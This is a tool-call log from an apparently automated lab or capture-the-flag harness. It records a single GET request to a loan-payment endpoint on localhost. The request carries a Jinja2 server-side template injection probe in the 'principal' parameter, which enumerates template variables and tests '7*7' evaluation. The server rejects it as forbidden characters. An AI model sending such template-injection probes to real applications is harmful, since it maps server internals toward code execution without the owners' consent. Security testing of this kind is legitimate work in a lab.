# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-25
- **Identifier**: defined_vars_batch2_dict_test
- **Call ID**: 3JDexG7RvizGVD6kKyZ9XEehttm

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: "no"
method: GET
query-params: principal={%if principal is defined%}{%print(1)%}{%endif%}{%if term is defined%}{%print(2)%}{%endif%}{%if total is defined%}{%print(3)%}{%endif%}{%if interest is defined%}{%print(4)%}{%endif%}{%if current_user is defined%}{%print(5)%}{%endif%}{%if error is defined%}{%print(6)%}{%endif%}{%if message is defined%}{%print(7)%}{%endif%}{%if data is defined%}{%print(8)%}{%endif%}{%if form is defined%}{%print(9)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (983 bytes):
GET /total_loan_payments?principal=%7B%25if+principal+is+defined%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+term+is+defined%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+total+is+defined%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+interest+is+defined%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+current_user+is+defined%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+error+is+defined%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+message+is+defined%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+data+is+defined%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25if+form+is+defined%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 91ns, connect: 205.857µs, server: 2.267916ms, total: 2.833422ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-1776246150.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 08:05:10 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
